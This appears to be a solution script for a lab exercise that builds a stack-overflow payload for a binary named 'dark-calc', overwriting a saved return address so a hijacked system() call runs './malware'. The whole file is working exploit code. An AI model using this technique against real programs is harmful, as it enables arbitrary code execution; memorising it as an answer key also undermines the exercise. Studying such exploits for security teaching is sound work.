#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

Idea: overflow input()'s 16-byte stack buffer, overwrite the saved return
address with a point inside eval() that loads rdi = command_buf and calls
system().  The beginning of the payload is "./malware\0"; strcpy() copies
that string into command_buf, so the hijacked system() call runs it.
"""
import struct
import sys

# 0x401a6b:  mov edi, 0x6030d0   ; address of command_buf
# 0x401a70:  call system@plt
PIVOT = 0x401A6B

payload = b"./malware\x00"          # copied into command_buf by strcpy()
payload += b"A" * (24 - len(payload))   # 16-byte buffer + saved rbp
payload += struct.pack("<Q", PIVOT)     # overwrite input()'s return address

sys.stdout.buffer.write(payload)
